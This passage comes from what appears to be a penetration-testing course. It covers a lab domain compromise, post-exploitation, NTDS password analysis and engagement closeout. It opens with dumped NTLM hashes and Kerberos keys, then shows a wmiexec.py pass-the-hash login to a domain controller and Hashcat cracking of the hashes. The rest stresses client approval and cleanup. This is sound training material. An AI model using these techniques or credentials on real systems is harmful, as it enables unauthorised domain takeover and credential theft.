starlight.ad\infra-adm:1106:aad3b435b51404eeaad3b435b51404ee:718cda672a2d0ff64de5d07df61a4a48:::
starlight.ad\jane:1107:aad3b435b51404eeaad3b435b51404ee:de2c5402c20719b4aa7845d3d1f3fb37:::
starlight.ad\tom:1109:aad3b435b51404eeaad3b435b51404ee:da47257f774dc7a24a964889f6ce7a7a:::
krish:1110:aad3b435b51404eeaad3b435b51404ee:cf5fd610b326e61f175e3a9bac4751f9:::
WIN-JJT15CGJ6GO$:1000:aad3b435b51404eeaad3b435b51404ee:65e1e37c574c7848b009a601994e4e49:::
HTB-01$:1103:aad3b435b51404eeaad3b435b51404ee:be60f47549ed5dca13a991b3b5a46c91:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:4a7b4ba1672b7e31548c13f69d5a281c09f3bc6e66d8ab8dd106f5fac57667fd
krbtgt:aes128-cts-hmac-sha1-96:594b69a363fc9b471f4846e2c381f004
krbtgt:des-cbc-md5:51f8860d79d9cb70
starlight.ad\jdorian:aes256-cts-hmac-sha1-96:8f9c132837b0e15860c8e86e1a92cab5ccdd00eaf3806d54c047b5716825964b
starlight.ad\jdorian:aes128-cts-hmac-sha1-96:cd145638e4714b266617997bcfef1611
starlight.ad\jdorian:des-cbc-md5:1f6d37ce6d4625b6
starlight.ad\smith:aes256-cts-hmac-sha1-96:50a4a6f7c1bf39e16b18ce9418c8ac8890251c85349b3a0d7bb7aa9e099c67ad
starlight.ad\smith:aes128-cts-hmac-sha1-96:cc8efe8c4b5c8149244ff9e44cd829dd
starlight.ad\smith:des-cbc-md5:aba8751968dc8adc
starlight.ad\infra-adm:aes256-cts-hmac-sha1-96:b36b022029913d3c4a18a0c830d14d8582d6f1a09b6d5a6dfcb7c795ccbfac92
starlight.ad\infra-adm:aes128-cts-hmac-sha1-96:45cf7b01a48207d442a5ef2a0c8014ba
starlight.ad\infra-adm:des-cbc-md5:3451c7dccd68f73b
starlight.ad\jane:aes256-cts-hmac-sha1-96:20826d728045edab7e193adc067aa37637426b9ebeebd45fa5ea9a57e3bf1a58
starlight.ad\jane:aes128-cts-hmac-sha1-96:e84cd9f171a8ab5c7b1f6f0ba3ba605a
starlight.ad\jane:des-cbc-md5:80a2794fefa4b945
starlight.ad\tom:aes256-cts-hmac-sha1-96:7bc9a81c3bd7204ac85fb5d32957eb566d66581eb74d2ca6643d17a356dd0ba0
starlight.ad\tom:aes128-cts-hmac-sha1-96:16754745ce31c065fd00472ef128cfed
starlight.ad\tom:des-cbc-md5:7c5ddc64d6ba793b
krish:aes256-cts-hmac-sha1-96:fd9e7c15a164d9d0bc4d780576ea95ee9963e1814577e4ed9a18b31df04746c5
krish:aes128-cts-hmac-sha1-96:e58c9c79a338b283e65a20b9131e38b7
krish:des-cbc-md5:2a3b2379b9021a68
WIN-JJT15CGJ6GO$:aes256-cts-hmac-sha1-96:3e0389f42f7047b91fbf18a2c7baf4bba5c213b03f903ce4fa02eab52bf3ab48
WIN-JJT15CGJ6GO$:aes128-cts-hmac-sha1-96:a8c6a7be10b2322381f882482747e8cf
WIN-JJT15CGJ6GO$:des-cbc-md5:f20e08370bb9bc91
HTB-01$:aes256-cts-hmac-sha1-96:31fe0690a25a279c1000422762e5c7df85a12a503f8140f6f3192d0855dd4fde
HTB-01$:aes128-cts-hmac-sha1-96:22143943593c04c708544243e4100d48
HTB-01$:des-cbc-md5:10943eb343925b9d
[*] Cleaning up...
```

We can now use the NTLM password hash for the built-in Administrator (RID 500) account to remotely access the domain controller with tools such as NetExec, Evil-WinRM, psexec.py, etc. We'll use `wmiexec.py` to log in to the Domain Controller remotely and confirm the domain compromise.

```shell
wmiexec.py administrator@172.16.10.72 -hashes :f2c3fde002870b5ef761<SNIP>

Impacket v0.12.0.dev1+20240826.122401.27c196f8 - Copyright 2023 Fortra

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
starlight\administrator
```

At this point, we've compromised the domain starting from a relatively basic wireless attack. This scenario shows the power of these attacks and the importance of learning the methodologies taught in this path. While understanding wireless does not guarantee that we'll compromise wireless networks during every engagement, wireless attacks are another essential skill to have in our back pocket when needed.

----

## Closing Out

In the next section, we'll discuss post-exploitation best practices and how this engagement phase can provide extreme value to our client.


# Post-Exploitation

---

Post-Exploitation is a key phase of the penetration testing process. This is where we can demonstrate actual value to a client, not just by showing that we obtained Domain Admin access, but by leveraging these privileges to access key resources in the internal network. Some clients may provide us with specific "flags" to attempt to access after compromise, such as a restricted network (i.e., PCI or FedRAMP), an ICS environment, key databases, or specific data types, depending on the nature of the company's business. Others will ask us to demonstrate sensitive data access, while others are unsure and require some education. These are the scenarios where we, as the consultant, can step in and show them the impact. Before attempting post-exploitation, it is essential to understand the business and the key data types present in their network: a payment processor, medical data, sensitive R&D documents, investment data about high net worth individuals, SCADA systems, among others.

The reason for performing post-exploitation is to show the client whether they have significant gaps, such as every Domain Admin being able to access everything in the network. If this is the case, they may want to implement a tier administration/tiered access model combined with Privileged Access Management (PAM) so that not every single admin can access everything.

Here are some key data points to look for to demonstrate impact:

- `Sensitive file share discovery`: Show what types of data any Domain Admin can access so they can decide if they need to implement better Role-Based Access Controls (RBAC). Data often found on file shares includes payroll data, customer health data, company strategic planning and investments, R&D documents, and sensitive HR documents, among others.

- `Access to customer databases`: If no particular admin requires access to the database data, then this should be restricted to those who explicitly require access for their day-to-day role.

- `Unrestricted data exfiltration`: Is it possible to remove "dummy" data from the environment easily without any type of alert? This may include sample Social Security numbers or credit card data. It should be noted if it's possible to exfiltrate data to free file-sharing services.

- `Password reuse on sensitive systems`: If we can obtain cleartext Domain Admin credentials, we can demonstrate issues with password reuse if any admin reuses the same password for key infrastructure, such as a hypervisor or critical network devices.

- `Ability to create new admin accounts`: This is a key test to ensure proper monitoring is in place, ideally to at least catch privileged account creation (e.g., Domain Admins or Enterprise Admins). However, it demonstrates even further maturity if the client has the capabilities to detect ANY new account creation in the domain.

- `Exposed cleartext credentials in configuration files`: Demonstrate that secrets are stored insecurely and can be harvested easily. When left in place, they can massively increase the spread of a domain compromise that otherwise would be semi-contained if secrets were stored properly.

- `Demonstrate gaps in detection capabilities`: Was NTDS dumping not alerted? Was the IT team overlooking pass-the-hash attacks against a domain controller? Demonstrate key actions, including dates/times, so the client can correlate them to their logs and enhance monitoring/alerting if needed.

These are just some examples of providing further value after a domain compromise. There are plenty of other ways, and they will differ (sometimes significantly) from client to client, depending on their industry, the nature of their business, and their environment's architecture.

----

## Active Directory Password Cracking (NTDS) & Analysis

One crucial exercise for showing impact and reinforcing a finding, such as “Weak Active Directory Passwords”, is performing NTDS password cracking using a tool such as Hashcat. In any engagement, it is important to obtain permission from the client during the engagement kickoff call for any offline password cracking, such as using a GPU cracking rig, which would require transferring password hashes from the attack box in their network. If they do not approve this exercise, it is still possible to perform cracking using the CPU on our testing machine to catch low-hanging fruit (weak passwords). Still, we will not be able to perform a more in-depth analysis of their overall domain password strength.

The domain password analysis is typically used as evidence for a weak passwords finding and can be included in the report as an appendix to show data points such as:

- Number of password hashes obtained after the domain compromise.
- Number of password hashes cracked (and time taken).
- Percentage of password hashes cracked.
- Top 10 most common passwords in the environment.
- A breakdown of password lengths (i.e., how many cracked with 7, 8, 9, 10, etc. characters).
- Number of Domain Admin and Enterprise Admin passwords cracked.
- A breakdown of accounts that share passwords (e.g., jsmith and jsmith_adm share the same password).

The listing of accounts that share passwords can be another powerful visual and can be included even if the account passwords do not crack since NTLM password hashes can be used for a Pass-the-Hash attacks. It's all too common to obtain an NTLM password hash during an engagement and find that it is reused for similarly named, more privileged accounts.

With the NTDS in hand, we'll run a quick password-cracking analysis with a single wordlist to see how many passwords will crack. In a real-world exercise, we would perform additional password cracking with larger wordlists, rules, and even masks created based on an analysis of passwords cracked initially. We'll use mode `1000` for NTLM.

```shell
hashcat -m 1000 starlight_ntds /usr/share/wordlists/rockyou.txt

hashcat (v6.2.6) starting

<SNIP>

cf5fd610b326e61f175e3a9bac4751f9:<SNIP>               
31d6cfe0d16ae931b73c59d7e0c089c0:                         
58a478135a93ac3bf058a5ea0e8fdb71:<SNIP>              
             

<SNIP>      

                                                          
Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 1000 (NTLM)
Hash.Target......: starlight_ntds
Time.Started.....: Sat Nov  1 09:41:13 2025 (15 secs)
Time.Estimated...: Sat Nov  1 09:41:28 2025 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:  1052.6 kH/s (0.17ms) @ Accel:512 Loops:1 Thr:1 Vec:8
Recovered........: 3/11 (27.27%) Digests (total), 3/11 (27.27%) Digests (new)
Progress.........: 14344385/14344385 (100.00%)
Rejected.........: 0/14344385 (0.00%)
Restore.Point....: 14344385/14344385 (100.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: $HEX[206b72697374656e616e6e65] -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#1..: Util: 44%
```

Here we can see that we were able to crack nearly 30% of domain passwords on a CPU using a standard wordlist. We can then use Hashcat to show which accounts' passwords were cracked:

```shell
hashcat -m 1000 starlight_ntds --show --username               

Guest:31d6cfe0d16ae931b73c59d7e0c089c0:
DefaultAccount:31d6cfe0d16ae931b73c59d7e0c089c0:
starlight.ad\smith:58a478135a93ac3bf058a5ea0e8fdb71:<SNIP>
krish:cf5fd610b326e61f175e3a9bac4751f9:<SNIP>
```

Though Hashcat shows that three passwords were recovered, two of them were blank passwords for default, disabled accounts. So, in the report, we would only list the `smith` and `krish` accounts as affected accounts for the weak passwords finding.

To demonstrate further impact (after verifying with the client), we can attempt to access additional assets to show the true impact of a domain compromise. For example, with Domain Admin access, can we access key databases and file shares, or are additional controls in place? Are passwords reused for key infrastructure, such as ESXi and network devices, or can we find passwords saved in clear text within an Excel spreadsheet or another file on an IT file share? Domain compromise will resonate with a technical audience. Still, to truly convey the impact of a breach to non-technical audiences (with approval), we can provide additional value through a thorough post-exploitation exercise. It is important to note that we should not remove sensitive files or data from the client environment, nor take unredacted screenshots. We must demonstrate impact while also exercising caution and avoiding situations that could compromise our position or that of our clients.

---

## Final Thoughts

The attack paths in these modules demonstrated the dangers of misconfigured or outdated wireless networks. We also saw the importance of proper network segmentation (e.g., from guest wireless networks) and protections against credential theft attacks, along with a real-world scenario (based on an actual penetration test) demonstrating domain compromise starting with a wireless attack. Armed with the methodologies taught throughout this path, you can provide considerably more value to clients when assessing their wireless networks. Even if you perform various attacks that do not work, those efforts can be documented in the final report to show the client how well protected they are against modern attacks.


# Engagement Closeout

---

We've reached the end of the engagement period, but the job is not done. First, we should send an email to the client points of contact notifying them that testing is complete and providing a summary of findings. It is best to keep the customer informed of progress during testing so they are not blindsided by the most impactful findings on the last day. Constant communication is key. At this time, we should also make sure that notes taken during the engagement are complete and that we have enough screenshots and command output to formulate the attack path section of the report and show reproduction steps for any findings discovered during the engagement.

---

## Attack Chain Walkthrough

Write a step-by-step list of the actions taken during the engagement, from initial access through post-exploitation. This can then be used in the report to summarize the attack chain before detailing the steps, while also serving as a valuable exercise to ensure all necessary evidence has been collected. We do not want to realize during reporting that we are missing evidence, but no longer have access to the internal network. Though many clients will be understanding and re-enable access, it’s best to avoid these situations, as it may call into question the care taken during the assessment.

The `Documentation & Reporting module` is a valuable reference for tips on note-taking, evidence gathering, and how to structure a commercial-grade report.

---

## Report Findings

It is best to keep a running list of findings discovered during testing, sorted from highest to lowest impact, with associated evidence. Keeping this list during testing will make reporting much more streamlined and ensure that nothing is missed. It is easy to forget about or miss a finding if all you have to go on during the reporting phase is a mess of unstructured output and screenshots. Below is a list of findings that could arise from this engagement:

Wireless Networks:

- WPS enabled on AP with the default manufacturer PIN.
- WPA3 transition mode with weak credentials.
- WPA3 weak credential in use — online brute-force possible.
- Misconfigured Clients – lack of auth type validation in Enterprise Wi-Fi.
- Vulnerable router (RaspAP) with RCE and weak credentials in use.
- WPA2 Rogue AP + deauthentication to perform a social engineering attack.
- ARP spoofing on the guest Wi-Fi network.
- Management Frame Protection (MFP) not enforced on multiple APs.
- EAP Identity disclosure in WPA Enterprise.

Active Directory/Internal Network:

- Weak Active Directory Passwords - Weak passwords were discovered during testing and through NTDS cracking and analysis.
- Weak Directory Permissions - The web root on web server writable by all users.
- Insecure Credential Storage - Clear text password stored in a PowerShell script used for backups. 
- Weak Passwords in Use - Weak, crackable, passwords were discovered in a Cisco configuration file.
- Administrative Password Reuse - Password reuse was observed between Cisco account and a privileged domain account.


Each of these findings should be woven into the attack chain walkthrough section of the report to show how they contributed to compromising resources, along with being listed in the Technical Findings section with a table showing the description of the finding, security impact, reproduction steps, detailed remediation guidance, and any relevant outside resources for further reading. In any penetration test, some findings will not be directly used in the attack chain but are still worth reporting. The findings should be structured in a way that the individual tasked with remedation can recreate the steps taken, if needed, both before and after remediation.

---

## Post-Engagement Cleanup and Closeout

During testing, we should have noted down all scans, attack attempts, files placed on systems, accounts and systems compromised, and changes made (accounts created, configuration modifications with prior approval, etc.). At this time, while we still have access, it's important to go back through and remove any uploaded files (tools, scripts, shells, etc.) and restore any changes made. All changes and file uploads should be included in the report, even if we were able to revert them. We should also have kept a log of activities along with timestamps. This will help in the future if the client receives a delayed alert or comes across a file that was left behind on a system. Ideally, we should make minimal to no changes during an engagement, and anything beyond a low impact change (i.e., uploading a script for further enumeration) should have written approval from the client. Do not make high-impact changes, such as changing an account password of making a major configuration change without first discussing with the client, outlining the reason and potential impact, and allowing them time to make an informed decision. Oftentimes, we may find ourselves with a really interesting attack path, but one step along the way would require a major (potentially breaking) modification. In these situations, it's best to coordinate with the client on either careful exploitation or merely noting down the potential attack steps for their information but not fully performing the attack. In any engagement, maintaining an open dialogue and overcommunication is a better course of action than ending up on a call with the client defending why you made a breaking change that took down multiple key production systems.


---

## Next Steps

Now that you've completed this module, it's worth revisiting the lab without the guide or with minimal guidance to test your skills. Make a list of all the skills and associated modules covered in this lab and revisit topics you still have trouble with. Use this lab to hone your craft, try out different tools and techniques to complete the lab, and practice documentation and reporting.


